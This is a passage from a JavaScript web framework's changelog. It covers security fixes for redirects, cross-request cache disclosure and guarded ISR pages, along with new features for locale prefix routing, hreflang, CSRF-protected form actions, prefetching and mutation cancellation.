  and prerender fails the build naming the target. A deliberate off-origin redirect says so
  with `unsafeUrl(...)`, the same brand the render gate honours, unwrapped at the boundary
  so no marker object reaches a header. `<meta http-equiv="refresh">` built through
  `useHead` answers to the same rule, parsed per HTML's declarative-refresh steps (the
  `url=` prefix is optional and `;`, `,` or bare whitespace all separate, so a naive `url=`
  scan misses most legal spellings); every other meta keeps its absolute URLs, so `og:url`
  and `og:image` are untouched. Unchanged by design: `<Link>` (user-initiated) and
  `@azerothjs/http`'s `redirect()` (a raw `Location` header value, whose job includes
  off-origin flows). Two adjacent fixes ride along: a redirect 302 now carries
  `cache-control: private, no-store`, since a bare 302 is heuristically cacheable and a
  shared cache could replay one visitor's redirect; and the object form's query and hash
  now survive server-side rendering, where only the pathname used to.

- **A streamed response left its request scope mid-body, sharing one identity's cached
  data with every later stream.** A pull's async context is whoever DISPATCHED it - the
  adapter, or the consumer's own pace - so a synchronous producer's reads resolved the
  process-wide default scope from the second chunk on: alice streamed and completed, then
  bob streamed and read alice's data with zero fetches, and the same stream flipped
  behavior on consumer pace alone. Every monitored pull and cancel now re-enters its
  request context explicitly (the boundary is a Node implementation detail, not a spec
  guarantee), so a streamed body's isolation unit is the full response lifetime:
  per-request caching holds at every chunk, and a disconnect that tears the request down
  mid-pull completes the in-flight read silently on the released cache's path. `sse()`
  teardown re-enters too: `connection.signal` abort listeners run in the request scope
  they belong to, via a context snapshot taken at construction. One shape remains the
  app's: a producer callback subscribed to an external emitter runs in the emitter's
  context - capture what it needs before subscribing, or wrap it in a work-unit root
  (`runInWorkUnit`).

- **A server that never rendered a page cached loader data process-wide, serving one
  identity's reads to every other.** The data cache refused the default scope only after
  a render latched it, so on a plain API server - WebSocket handlers, cron jobs,
  module-construction code - every `cached()` read outside a request landed in ONE
  process-wide registry: socket B read socket A's value with zero fetches, and four cron
  runs shared the first run's data for the retain window (five minutes by default,
  indefinite while subscribed). The cache now fails closed on positive server evidence:
  every `@azerothjs/http` entry point (`App` construction, `serve`, `serveH2c`,
  `toFetchHandler`, the request root) marks the process, and from then on a default-scope
  read gets no cache - correct data, fresh fetch, no disclosure. Requests are unaffected
  (their scope is per-request), browsers are unaffected, and a latched server render
  behaves exactly as before; default-scope reads at boot, before the first render, fall
  under the breaking change below. BREAKING for a server that deliberately used
  `cached()` as a process cache outside requests: those reads lose entry reuse and
  single-flighting, and their `revalidate` becomes a no-op. Wrap unit work (a WebSocket
  message, a cron run) in a work-unit root (`runInWorkUnit`) so it owns a real scope, or
  hold true process-lifetime values in module-local state instead of the request-data
  cache. A process using `@azerothjs/ws` or `@azerothjs/cron` with no `@azerothjs/http`
  import anywhere carries no azeroth scoping surface and keeps the old fail-open
  behavior - wire `runInWorkUnit` there.

- **An ISR cache hit served guarded pages without running guards, disclosing the first
  visitor's loader data to strangers.** `registerIsr` answered from the page cache before
  any routing, and guards run only inside the renderer - so once one authorized visitor
  warmed a guarded page, every later request inside the revalidate window received that
  visitor's rendered page, private handoff data included, with the guard never consulted.
  A guard makes a page a function of the request's identity, and an identity-dependent
  page has no business in a shared cache, so the combination now cannot exist, refused at
  every surface:
  - `mountPages` and the prerender pass both REFUSE a `render: 'static'` page (plain,
    enumerated, or ISR) whose route chain carries a guard - declaration-based, even when
    the guard would pass at build time, naming the guard-carrying route. Move the guard
    into a server-rendered subtree, throw `redirect()` from a loader (live-rendered
    requests only; it never runs for prerendered bytes), or use `render: 'server'`. The
    one exemption is a wildcard static page without `revalidate`, which never serves
    files. The mount-time refusal means a server-only upgrade against a pre-fix dist
    fails the deploy loudly instead of serving stale guarded files; rebuild the client
    dist as part of upgrading across this fix, and clear any persistent page-cache
    directory (`FilePageCache`) - pre-fix entries may hold a visitor's private HTML at
    rest.
  - An ISR URL that matches a guarded chain elsewhere in the route table (an overlap the
    static checks cannot see) is gated ahead of the cache, the prerender seed, AND the
    shared in-flight render: it renders live per request and answers
    `cache-control: private, no-store` with `x-azeroth-cache: live`, reported once per
    registration through `onError` as a policy notice.
  - Every guarded 200 and streamed response now carries `cache-control: private,
    no-store` - server-rendered pages included, which previously answered with headers a
    shared cache one hop out could store. A guard veto (403) or redirect (302) on the
    plain server path keeps its existing headers: neither is heuristically cacheable, and
    a veto renders nothing private to protect.
  - Boundary, stated plainly: this refusal keys on GUARDS. A loader that reads request
    identity without a guard is invisible to it - keep personalized loaders off ISR and
    static pages.

### Fixed

- **Under `locales.routing: 'prefix'` every page hydrated into the app's 404 fallback.** The
  server stripped the prefix and rendered the right page, but nothing told the client: the
  browser at `/fa/about` matched no route, refused the loader handoff and rendered "Not found"
  over the correct markup, every `<Link to="/about">` left the language, and `<Form>` posted
  to the bare path. The prefix now travels the way the language does: the kit derives it from
  the url's own first segment, pins the render to it (`PageRenderOptions.base`, held for a
  streamed response's continuations through `RenderToStreamOptions.base`), stamps
  `<html data-azeroth-base="/fa">` on every response that lives under a prefix, and a router
  built with no explicit `base` adopts the stamp on the client and the pin on the server. So
  `/fa/about` matches `/about` on both sides, the handoff adopts, the SERVED anchors already
  read `/fa/...`, `<Form>` posts to the page it is on, and `router.href` is the prefixing
  helper an application had to hand-roll. A router's base also matches its percent-encoded
  spelling, so `/%66a/about` hydrates like `/fa/about`.

- **A server redirect under a prefix left the language.** A guard or loader redirect, a
  page action's `redirect('/login')` and the rendererless gate's verdict all wrote the bare
  target, so the reader was renegotiated into whichever language the headers picked. Every
  render-derived `Location` (whichever renderer built it, `pageResponse` applies it), the
  gate's verdict and the action's native 303 are now answered in the request's url space:
  `/login` becomes `/fa/login`, an external url is untouched, and a relative spelling
  (`login`, `?page=2`) is left for the browser to resolve against the prefixed request url.
  A page action's relative target is resolved once against the prefixed request url and sent as
  a `Location` to a native submit and as the app-space path to the enhanced one, so both land on
  one url; a relative target that climbs out of the prefix is refused.

- **A prefixed url could be served the unsuffixed prerendered file.** When a page's
  per-language artifact was missing, both static mounts fell back to `index.html`, which
  carries no stamp and unprefixed anchors. Under prefix routing a prefixed url now takes the
  per-language artifact or the live render (or the bare shell), never the unsuffixed file; the
  fallback stays for a negotiated url, which is what it exists for. A per-language artifact
  served for a prefixed url must carry the stamp: one that does not (a build that ran without
  `routing: 'prefix'`) answers 500 and names the file and the option through `onError`, from
  both static mounts (checked once per file version) and from the ISR seed, before its bytes
  can enter the cache.

- **`<Link to="/">` under a base rendered `/fa/` while the mount, the locale redirect and the
  hreflang set named `/fa`.** The root now collapses onto the base itself for every spelling,
  query and hash included (`/fa`, `/fa?a=1`, `/fa#top`); with no base nothing changes.

- **A regenerated ISR copy lost its language.** The background regeneration handed the renderer
  no locale, so a page cached under a Persian key was refreshed as an English render and served
  from that key until the next refresh - in every routing mode. Every shared render now takes
  the same inputs, the language included.

- **A failed ISR regeneration dropped the copy and 500d the next reader.** A render that returned
  `error` deleted the entry, so one upstream hiccup demoted a cached page to a live 500 for the
  reader who happened to arrive next. A failure (a throw or an `error` result) now keeps the
  stale copy, holds the key for one revalidation window so a fast-failing loader renders at most
  once per window instead of once per request, and reports ONE notice per distinct fault with
  the failing levels as its `cause` - a repeat of the same fault says nothing until the key is
  written, dropped, or the fault changes. A change of outcome (a redirect, a veto, a 404, a
  non-200) still drops the copy so the live outcome surfaces. A write that lands while a slow
  failure is in flight makes that failure arm and report nothing.

- **On a site with `locales`, every ISR page needed a second request to earn a cache slot.** The
  admission rule compared the cache key with the pathname, and a locale-keyed key never matches
  its pathname, so a page's own identity was treated as visitor-supplied width. Admission now
  asks whether the request carries a query, whatever the language.

- **A loader that failed during an ISR production was reported to nobody.** The production and
  the guarded live paths now forward each failed level to the kit observer as it happens; the
  regeneration path folds them into its one notice.

- **An enumerated static page never served its file under prefix routing.** The mount named
  the artifact with the language prefix still in the path (`fa/docs/intro/index.fa.html`),
  which the build never writes, so every request live-rendered. It now serves the file, with an
  ETag and 304s, a trailing slash included; the unsuffixed file still answers when the
  language file is absent.

- **A localized ISR page never seeded from its prerendered artifact.** The seed lookup required
  no language to be resolved, a condition left over from before it could name a language file,
  so under any `locales` configuration the first request of every ISR page rendered instead of
  reading the file the build wrote. It now seeds from `index.<locale>.html`; the unsuffixed file
  is never a localized seed.

- **Prerendered pages carried no hreflang links.** The prerender pass handed the renderer no
  alternates, so under prefix routing a file served for `/fa/about` named no other language.
  With `routing: 'prefix'` the pass now writes the set into every artifact as root-relative
  hrefs, which resolve to the live render's absolute set at whatever host serves the file.

- **A server-side loader failure was lost at hydration, and published to the shared cache as a
  value.** A page whose loader failed or declared `notFound()` on the server seeds the client
  with that failure so the first paint matches the server's markup. With the data cache live -
  which it is in every browser - the seed went through the shared cache entry: the entry was
  written `undefined` as a settled value, then mirrored back over the page, so the error was
  gone (`isNotFound(error())` false, the missing UI replaced), the server's markup was thrown
  away as a mismatch, and every other reader of that key adopted `undefined` as loaded data. A
  streamed page's failed resource seed went the same way, and its VALUE seed was published as
  `undefined` too. A failure seed now stays the reader's own - the entry is never written and
  the seeded error stands until the entry settles with a real value or error - and a value
  seed is published from the seed itself. Every hydration spec in the suite had rendered its
  server markup in-process, which disables the cache for the rest of the test; the specs that
  cover this now reset it before the client boot.

- **A loader that threw synchronously was answered as a bare, cacheable 500.** A loader has two
  ways to fail - return a rejected promise, or throw before returning - and only the first was
  judged as a loader failure. The second escaped the settle that runs a route's loaders and left
  the renderer as an ordinary throw, so the kernel answered its JSON envelope with no
  `cache-control` at all (a shared cache may store and replay a 500 that declares nothing), the
  page's own error UI never rendered, a thrown `notFound()` answered 500 instead of 404, a thrown
  `redirect()` answered 500 instead of redirecting, and every level below the throwing one was
  never invoked. The call now settles: a synchronous throw is judged by exactly the rules a
  rejection is judged by, and the levels below it run as they do for a rejection.

- **An enumerated static page told shared caches nothing about its language.** The handler for a
  parameterised `render: 'static'` route picked the reader's language, served that language's
  prerendered file, and declared no `Vary` at all - on its 200, its 304, its range answers and
  its unsuffixed fallback alike - so a shared cache was told it MAY store the page and told
  nothing about what chose its bytes: one reader's language went to everyone after them. Both
  file returns now pass through the same stamp every other negotiated answer does.

- **A shared cache could replay one reader's language to a reader who had chosen another.** A
  negotiated response named the cookie in `Vary` only when the cookie had decided it. A cache
  matches a stored response on the fields THAT response named (RFC 9111 section 4.1), so a page
  stamped only with the header was handed to a later reader whose cookie chose otherwise. A
  negotiated response now names every source that can decide it, as one exact string, and nothing
  when nothing can: a site publishing one language no longer carries a `Vary` it did not need.
  The bare-path redirect under prefix routing derives its `Vary` from the same rule instead of a
  literal.

- **Two languages of one page could share a strong ETag.** Static file serving derived the
  validator from size and mtime, and one prerender pass writes both language files at one length
  a millisecond apart - identical on a reproducible build - so a revalidation carrying the other
  language's tag was answered 304 and the cache kept the wrong document. The validator now folds
  in the served file's identity, which is the general rule an entity tag was always meant to
  keep: two files under one url never share one.

- **A `default` the site did not publish could redirect the whole site into a 404.** The
  named default was trusted rather than resolved; under prefix routing every first visit was sent
  to a prefix no mount served. It is now resolved against `supported` like any reader's tag.

- **A component with a fragment root rendered on the server and blanked the page in the browser.**
  A fragment root lowers to the array of its roots. The h()-tree path that serves SSR and
  hydration accepted the array, but the template-clone path that a browser build runs handed it
  straight to `insertBefore`, which throws on a non-node, so a parent slotting such a component
  (an account shell with a signed-in and a signed-out branch, say) rendered nothing after the
  title. The slot binder now splices every root in at the slot position, the same treatment a
  hole already gives a multi-node value, and the three modes agree on the output.

- **A parameterised `cached()` fetcher could not be typed as a revalidate, patch or invalidation
  target.** `revalidate(getUser, [42])`, `patch(getUser, [42], next)` and `invalidates:
  [getUser]` were compile errors for any family taking an argument, although the documentation
  showed all three, because the target type pinned an empty argument list. `revalidate` and
  `patch` now infer the family's own argument list, so the arguments are checked against it, and
  `invalidates` accepts a family of any arity through the new `AnyCachedFetcher` type.

- **`<Image>` froze its `alt` and `src` when they came from markup.** Markup passes a component
  prop as a GETTER on the props object, so reading one during setup resolves it once and discards
  the laziness the protocol exists to provide - which is exactly what the component did. On a page
  whose language can change, the picture kept its original alt text: a sighted reader saw the page
  switch language and a screen-reader user did not. `alt` now accepts a getter like `src` already
  did, and every attribute that can change is handed to the renderer as a function, so a literal, a
  markup expression and an explicit getter all behave the same way.

  Worth stating plainly, because the type suggested otherwise: `src` was affected too. It was
  reactive only when the caller passed an explicit function, which markup interpolation never
  produces - so `src={ url() }` was as frozen as `alt` was, and the two-branch code that forked on
  whether the caller happened to pass a function is now one path. Widening `alt`'s type alone would
  NOT have fixed this: `alt={ expr }` compiles to a getter returning a string, so a `typeof value
  === 'function'` test still misses it.

- **A scaffolded app rendered nothing when the devtools panel failed to load.** The generated
  entry point installed the development panel behind a TOP-LEVEL `await import(...)`. That await
  is part of module evaluation, so any rejection aborted the module and the `render`/`bootClient`
  call after it never ran: a completely blank page whose only console error named the devtools
  module. The obvious reading - "devtools is broken" - was wrong; the app was broken, by devtools.
  The import is now guarded in both the frontend and fullstack templates, so the panel failing
  costs the panel and nothing else. A development-only diagnostic must never be able to stop the
  application from starting, whatever the trigger: a stale build, a partially installed package,
  or a dev server that will not serve the path (which is the ordinary case when a project links a
  framework checkout outside its own root, since that is served through a path the dev server
  restricts by default).

- **A fragment-rooted component crashed on the client and never hydrated.** `<>...</>` is
  normative grammar, and the compiler's own multiple-root diagnostic tells authors to wrap
  sibling roots in one - so this was reachable through the recommended fix. Both compiler
  backends emit a fragment as an ARRAY, with static text inside it as a plain string, and the
  three mount paths each re-implemented their own narrower handling of the root instead of using
  the renderer routine every other child goes through. `render` appended array items straight to
  the container, so `<> hello <b>x</b> </>` threw on the string; `renderTest` did not handle the
  array at all; and `hydrate` rejected an array as unhydratable and fell back to a FULL CLIENT
  RENDER, throwing away and rebuilding server markup on every fragment-rooted page - silently,
  because the warning is development-only and the resulting HTML is byte-identical. Only node
  identity revealed it. All three now go through the shared routines (`appendChild` on the mount
  side, `hydrateChild` on the adopt side), which already resolved arrays, getters, nodes, slot
  handles and text for every non-root child. The hydration mismatch net is not weakened by this:
  it moves from a test of the root VALUE's shape to the cursor exhaustion check, which validates
  the whole consumed range.

- **`MountNode` did not describe what a component can return.** It admitted only a single element
  or fragment node, while the compiler emits the array form for a fragment root, `render`
  documented the array in its own JSDoc, and the implementation cast past its signature to
  iterate it. The documented, diagnostic-recommended pattern therefore failed to type-check. It
  now includes the fragment form, and the five entry points that had restated a narrower version
  of the same idea by hand (`renderToString`, `renderToStream`, `renderToDocument`, `renderBody`,
  `renderTest`) all use the one type. Widening it is what surfaced the two runtime defects above;
  fixing only the type would have turned a compile error into a crash.

### Changed

- **`setLocale()` in a document that carries a url prefix is a navigation.** The url names
  the language there, so the switch writes the cookie and leaves for the sibling document
  (`/fa/about?q=1` to `/en/about?q=1`, the root to `/en`) instead of relabelling a document
  whose url still says the other language. Without a prefix it behaves as before.

- **`<Form action>` is joined onto the router's base only when it is an absolute app path.** A
  relative spelling (`''`, `?page=2`, `subscribe`) and an external url are used verbatim, as
  the browser resolves them against the document; `/x` becomes `/fa/x` under a prefix and
  `/app/x` under a configured base, where it was posted unprefixed.

- **`createRouter`'s `base` has a documented default.** Left unset, a router adopts the prefix
  the served document declares and otherwise has none; `''` or `'/'` opts a secondary router
  out. A stamp that is not `/` plus one language tag is ignored.

- **The document stamp pass runs on every response.** A shell that already carries
  `data-azeroth-base` loses it wherever the response derives no base, `lang` and `dir` are
  rewritten only when a locale exists, and a shell with nothing to strip goes out byte for byte.

- **`.well-known` is servable through `/_image`.** The endpoint had its own dotfile rule without
  the RFC 8615 exemption every other server in the framework applies; with one shared rule it
  serves `/.well-known/...` like the asset handler does. Every other hidden name stays hidden.

- **Every static file's ETag changes once on upgrade.** The validator now carries a third group
  naming the served file, so a client holding an old tag revalidates once and is then cached as
  before. Conditional requests, ranges and `If-Range` are unchanged.

- **A page action's guards are selected by the page, not by the request url.** The kernel
  dispatches a POST on one spelling of a path and a url walk would select a route chain on
  another, and the two disagree: a dot-segment target, a percent-encoded language prefix, a
  static route declared after a parameterised sibling, and a path declared with a doubled
  trailing slash each ran a page's write under some other page's guards, or none. The action now
  runs the guards of the pattern its POST was registered for, with the params the kernel bound,
  so no spelling can separate a write from what gates it. A page whose renderer was built over a
  different route table can no longer answer a blocked submit with the protected page either:
  that answer must be the refusal, or it is not served.

- **An enhanced submit whose action redirects now navigates.** The server answered a 303 whatever
  the client asked for, `fetch` followed it, and `<Form>` received the HTML of the target page and
  reported a transport failure. A client that asks for JSON now receives `{ ok: true, redirect }`
  and `<Form>` navigates there, for an action's own redirect and for a guard's.

- **`<Form>` treats an answer that is not the action's own as a refusal by the server.** A 401,
  403 or 500, or any body without an `ok` field, settles `onSettled({ ok: false })`, leaves the
  previous validation result in place instead of clearing it, and logs the status once; the
  "could not be sent" report is reserved for a failed fetch. `onSettled` gains an optional
  `redirect` field.

- **An `action` is refused on a static page and on a layout.** A prerendered or cached page has no
  request to mint a form token for, so its form could never submit without JavaScript; a route
  with children has no page of its own to post to, and its action was dropped silently. Both are
  now mount and build errors naming the fix (`render: 'server'`; declare the action on the leaf).
  A wildcard static page without `revalidate` keeps its action, since it renders per request.

- **Under prefix routing a page accepts its form at every url it is mounted at.** The POST was
  registered at the bare path only, so the enhanced submit, which posts to the browser's
  prefixed url, answered 405. It is registered at the bare and the prefixed paths.

- **A guard veto is now its own state, and it lands on the URL it denied. BREAKING.** A denied
  navigation used to rewind to the previous location, and a cold load of a denied URL rendered
  the `<Routes fallback>` - the same UI as a genuinely unknown URL, while the server answered
  403 for one and 404 for the other. Three behaviours for one state, none of which the app could
  observe: clicking a link to a denied route was a silent no-op, and a deep link to it showed a
  "not found" page under a 403.

  A veto now settles AT the target URL in the blocked state. `router.state()` reports it, and
  `<Routes blocked={...}>` renders it with the status. Apps that declare no `blocked` keep
  rendering `fallback`, exactly as before. What changes for every app is the URL after a vetoed
  in-app navigation: it is the target, not the previous page. If you relied on the rewind, read
  `router.state()` and navigate yourself.

- **A loader that fails no longer costs the whole page. BREAKING for a host that caught it.**
  `matchAndLoad` ran the chain's loaders all-or-nothing, so one failing level threw away every
  other level's data and the request became a bare JSON 500 with no page at all - while the same
  failure on the client cost exactly that one level and left the layout standing. The two modes
  disagreed about the same fault.

  The chain now settles per level. Levels that loaded keep their data and render; the failed one
  settles errored, so the component's own `useLoader().error()` branch shows its failure UI, and
  the request is answered with that page at a real 500. `matchAndLoad` therefore RESOLVES where
  it used to reject: a host that wrapped it in `try`/`catch` to detect loader faults must read
  `handoff.failed` instead. The renderer reports the fault through the render's error observer
  (`phase: 'render'`) and answers a new `error` result kind, which every caching and prerender
  path already refuses by kind. Nothing about client-side navigation changes.

- **A loader's `notFound()` now reaches the level's own UI on the server too. BREAKING for a
  host that read the outcome.** The status was already right, and that hid the rest: a declared
  not-found collapsed the whole chain, so the server answered 404 and rendered the level as
  though it had simply loaded nothing. The `isNotFound(error())` branch the level's own
  component writes ran only after a client navigation, and every sibling level's data was
  discarded with it.

  It is now a per-level state like a fault, listed in `missing` and answered 404. The client
  rebuilds the real SENTINEL from it, so `isNotFound(error())` is true on the server exactly as
  it is on the client. `matchAndLoad` therefore returns a handoff where it used to return
  `{ notFound: true }` for this case; that outcome now means only what it always said it meant,
  that no route matched. A redirect is unaffected: it is a decision about the whole navigation
  and still ends the chain, by tree order rather than by which loader settled first.

- **The loader handoff wire format is now v4.** It carries the three new facts above -
  `denied`, `failed` and `missing`. A client reading an older server's payload ignores it and fetches
  normally, which is the existing skew behaviour. The version constant moved to its own module,
  because `router.ts` had the number written out as a literal: bumping the stamp alone would
  have made every client silently reject every handoff.

### Added

- **`PageRenderOptions.base` and `RenderToStreamOptions.base`.** The url prefix a document
  lives under, beside `locale`; the kit passes it at every render and the prerender pass under
  `routing: 'prefix'`, and `createPageRenderer` joins it onto the app path for the app it drives.

- **`PrerenderOptions.routing`** - `'prefix'` makes the prerender pass write each page's
  hreflang set into its artifacts; the default (`'negotiate'`) writes none, because outside
  prefix mode there are no per-language urls to name.

- **`containedFile(root, relative, options)` in `@azerothjs/http/node`.** The one rule for
  serving a file from under a directory: NUL refusal, the dotfile rule on the spelled path,
  logical containment, an `index` joined and re-checked below the root, a regular-file check,
  real-path containment (real against real), and the dotfile rule on the real path below the
  real root. `staticFiles`, the kit's prerendered-page seed and its image endpoint all read
  this one decision; before, each carried a copy and the copies had drifted.

- **`acceptLanguage: false` on `LocaleConfig`**, the switch beside `cookie: false`: the
  browser's header is never read, so every first visit lands in the site's own language, and a
  reader's cookie still wins because it is an answer they gave. The kit's `locales` option is
  now that same `LocaleConfig` plus `routing`, so `cookie: false` reaches it too.

- **One url per language, and the `hreflang` that needs it.** `locales.routing: 'prefix'`
  gives every language its own address - `/fa/about` beside `/en/about` - and redirects the
  unprefixed path to the reader's own. A shared link then means one thing: `/fa/about` is
  Persian for everyone who opens it, whatever their browser asks for.

  `hreflang` annotations are emitted only in this mode, and that is the point rather than a
  limitation: they annotate a relationship BETWEEN urls, so a set of them all naming one
  negotiated address tells a crawler nothing while looking like the page was annotated. They
  are reciprocal - every language's page carries the whole set including itself, which is
  what crawlers require and the most common way hand-built annotations are wrong - with an
  `x-default` pointing at the negotiating path.

  A prefixed page also carries no `Vary`: the url already says which document it is, so a
  shared cache holds every language at once instead of fragmenting on a header. The route
  table, loaders and prerendered file names are untouched, because the prefix is stripped
  before anything downstream sees the path. The redirect is a 302 rather than a 301, since
  which language a reader gets depends on who is asking.

- **Message catalogues, with the plural rules the reader's language actually uses.**
  `createMessages()` takes plain TypeScript objects - no format this framework invented - and
  the first one is the reference, so its keys become the type and a translation that forgets a
  key or invents one is a build error rather than an English string surfacing in a Persian page.
  Placeholders are `{name}`; one left unfilled stays visible instead of blanking.

  Plurals go through `Intl.PluralRules`. `count === 1 ? one : other` is what a hand-rolled
  catalogue reaches for and it is correct only for the languages whoever wrote it speaks: Arabic
  distinguishes six forms and Russian four, so those readers get grammatically wrong text from
  code that looks obviously right. Write only the forms your language uses; the rest fall back
  to `other`. A key missing from the reader's language falls back to the reference language,
  because a page in the wrong language is readable and a page of empty strings is not.

- **Locale-bound formatting.** `useNumberFormat()`, `useDateFormat()`,
  `useRelativeTimeFormat()` and `useListFormat()` are thin over `Intl` and bound to the
  locale signal, so a switch reformats a date without the component knowing it held a date, and
  a Persian reader gets the Jalali calendar without anything in the app knowing Persian has one.
  Applied to nothing automatically, deliberately: a localized digit is right in a sentence and
  wrong in an identifier, a price in a form field, or anything a machine reads back.

- **Every render mode keeps the reader's language.** `render: 'static'` builds one file per
  language (`about/index.fa.html` beside `about/index.html`) and the mount serves the
  reader's own, falling back to the unsuffixed file so a build predating the config still serves.
  ISR now keys its cache on the language as well as the url - without that the first reader's
  language was cached and served to everyone after them until it expired, which is the shape of
  bug a multilingual site notices last. Negotiated responses carry `Vary: accept-language`,
  and `cookie` as well when the reader's own choice decided it, named per response rather
  than always so a page is not made uncacheable for the sake of readers who never chose one.

- **`negotiateLocale(request, config)` for everything that is not a page.** The same rule pages
  are negotiated with, callable from an SSE stream, a JSON endpoint, or anywhere a response
  carries text but no document - so a site's API cannot answer in a different language from its
  pages. `docs/i18n.md` covers the whole surface.

- **The language of a page is now decided by the framework.** `mountPages` takes a
  `locales` config; given one, every request is negotiated and the page is served with its
  own `<html lang>` and `<html dir>`.

  Before this a built shell carried one `<html lang="en">` and it was emitted verbatim for
  every request, so a bilingual site served its Persian pages labelled English with no `dir`
  at all: laid out left-to-right for the reader, mislabelled for the crawler, and announced in
  the wrong language by a screen reader. Nothing in the framework could fix it, because the
  choice lives in a cookie and a header that a render cannot see.

  The reader's own choice outranks their browser's guess, and the header is read in PREFERENCE
  ORDER - a reader whose header is `en-US,fa;q=0.9` asked for English and would accept
  Persian, and answering in Persian because Persian appears at all gets that backwards. The
  cookie is resolved against the supported list rather than trusted, since it is reader-supplied
  text that would otherwise reach the document element.

  New API on `azerothjs`: `useLocale()` and `useDirection()` read the current language
  reactively, so anything derived from it redraws when it changes - a number reformats into the
  reader's digits without the component knowing it was a number. `setLocale(tag)` switches the
  page and remembers the choice in a cookie, which is what lets the NEXT request be rendered in
  that language on the server rather than corrected after it arrives. `parseAcceptLanguage()`,
  `resolveLocale()` and `localeDirection()` are the negotiation rules themselves, one
  implementation shared by both sides so they cannot drift. Direction comes from `Intl` rather
  than a table, so the languages a hand-kept table forgets - Central Kurdish, Sindhi, Yiddish -
  are right without anyone maintaining them.

  A streamed page stays in one language, boundaries included: the locale is pinned for the
  whole response rather than for the call that started it, so a component rendering inside a
  Suspense boundary that settles later still answers in the reader's language instead of the
  default. Verified in Chromium over a production build: a Persian page's inline-start border
  sits on the right and moves to the left when the language is switched, and the switch survives
  a reload as a server render.

- **A head and SEO guide.** `useHead()` shipped without user-facing documentation: it was
  reachable from the package entry and described only in its own JSDoc, so the rules that
  decide whether a fact reaches a crawler were not written down anywhere a reader would look.
  `docs/head.md` covers what can be declared, how nesting decides precedence, what the client
  does on unmount, the refusal rules above, and the one rule that matters on the server:
  a head fact must be resolvable during the synchronous main pass, which is where a route
  loader's data already is.

  It states the streaming limit plainly rather than leaving it to be discovered. On
  `render: 'stream'` the shell has flushed before a Suspense boundary settles, so a `useHead()`
  declared inside that boundary cannot reach the served document - bytes that have left
  cannot be edited. The declaration is dropped with a development warning naming the remedy.
  This is worth stating because the client applies the same declaration after hydration, so
  the page looks correct in a browser while a crawler never sees it. Both halves of that
  contract are now pinned by tests end to end over a real server: the drop and its
  diagnostic, and loader-derived facts reaching the flushed head on a streamed route.

- **`<Form>`: the same form, enhanced when there is JS.** It renders an ordinary
  `<form method="post">` carrying the CSRF token, so a browser with scripting off posts it
  natively. With JS the submit is intercepted and sent as a fetch that asks the SAME action for
  its JSON representation, then revalidates the page in place - no reload, no lost scroll. A
  refusal lands in `useActionResult()` either way, so the page is written once.

  This also closes a gap the browser found in the previous release of page actions:
  `csrfCookie` mints its token on the RESPONSE, so a visitor's very first page load rendered a
  form with an EMPTY token and its first submit would have failed its own check. `mountPages`
  now resolves the token BEFORE rendering - reusing the cookie a returning visitor has, minting
  one for a first visit - so the markup and the `Set-Cookie` carry the same value.
  `csrfCookie` skips minting when the response already carries that cookie, so composing both
  cannot leave the browser holding one token while the form carries another.

  A page action now answers what the client asked for: JSON when the request explicitly
  accepts it (`{ ok: true }` or `422 { ok: false, result }`), and the redirect-then-render
  otherwise. Asked positively, so a client sending no `Accept` still gets the browser answer
  rather than a body it cannot follow.

- **Page actions: a form that works with no client JS.** A route can declare an `action`, and
  `mountPages` registers a POST for that page's own path. Measured before this existed, a plain
  `<form method="post">` posting to its own page answered **405** with `Allow: GET, HEAD` - the
  mount was GET-only, so a page could not receive the form it rendered.

  Returning `undefined` means the write happened and the answer is a **303 back to the same URL**,
  so the loader re-runs and a refresh cannot re-submit (POST/Redirect/GET). Returning a value
  means it was refused: the page re-renders at **422** with that value readable through the new
  `useActionResult()`, which is where field errors go. Throwing `redirect(...)` sends the visitor
  elsewhere. A page with no action still answers 405.

  CSRF is verified BEFORE the action runs, and it had to be built rather than reused: a plain
  form cannot set a header, and `csrfProtect` documents itself as reading headers only so it can
  never consume a body the handler still needs. The token therefore travels in a hidden `_csrf`
  field, checked by the new `verifyCsrfField` against the same origin and token rules the header
  guard applies - both now call one implementation of each, so they cannot drift. The field is
  stripped before the action sees the form. Give `mountPages` the same `csrf` options you gave
  `csrfCookie`; the defaults agree, and a mismatch fails closed.

- **Prefetching: `<Link prefetch>` and `router.prefetch(to)`.** A link can warm its
  destination before anyone clicks it - lazy chunks download and loaders run - on `"hover"`
  (pointer-enter or keyboard focus), `"viewport"`, or `"render"`. Off unless asked for:
  prefetching spends a visitor's bandwidth on a guess.

  It fills the SAME cache entries the navigation reads, rather than a cache in front of them,
  which is what makes it worth having: hovering and then clicking fetches once, two links to
  one place cost one fetch, and a click landing mid-prefetch joins it instead of starting a
  second. Verified over real network requests in Chromium.

  A warmed value is now held for its first reader for 30 seconds. Without that hold a
  prefetch was discarded by the very navigation it was meant to make instant: a loader entry
  with no subscribers is refetched the moment something subscribes, which is right when
  nobody asked for its value and wrong when somebody asked early. The hold is spent by that
  first reader, so a later visit refetches like any other.

- **Mutations can be cancelled, and can say what overlapping runs do.** `run(input, { signal })`
  cancels one run and `mutation.cancel()` abandons every run in flight; the write now receives
  the signal as its second argument, so it can stop the request itself. A run whose signal is
  already aborted never calls the write at all.

  A cancel withdraws that run's optimistic guess, drops `pending()`, leaves `error()` alone -
  a cancel is not a failure to show anyone - and answers `{ ok: false, cancelled: true }`. Other
  runs keep their own guesses. The invalidation STILL runs: aborting a request cannot un-do a
  write a server may already have committed, so dropping the guess without refetching would
  leave the screen asserting a past it no longer knows. Disposing the surrounding scope does
  not cancel, because a click that starts a write should finish even if the component does not.

  `policy` decides what a second run does while one is in flight: `parallel` (the default, and
  what this did before the option existed), `drop` (refused before anything happens - the
  double-submit guard), `restart` (the runs in flight are cancelled and the newcomer takes
  over) and `queue` (the guess applies at once; the writes run one at a time in CALL order,
  for writes that do not commute). Each is deterministic under overlap: the ordering comes
  from when `run` was called, not from which request answered first.

- **A form can submit to a mutation.** `createForm`'s `onSubmit` now accepts a
  `Mutation` as well as a function. One option, two kinds of target: a mutation is what a form
  submits to, not a second form system.

  Passing the mutation rather than wrapping it is load-bearing, because the obvious hand-wiring
  is silently wrong. `onSubmit: (v) => save.run(v)` resolves even when the write was refused -
  `run` ANSWERS a refusal instead of rejecting - so `submitError()` stayed null and a form bound
  to it reported a success the server never gave. Handed the mutation, the form reads the
  outcome: the refusal lands in `submitError()`, and any field map it carries lands on the
  fields themselves (first path segment wins, the same rule `applyFieldErrors` applies on the
  api client, read structurally so the framework keeps no dependency on the server package).
  `submitting()` covers the whole run, so a button binds to one flag rather than two.

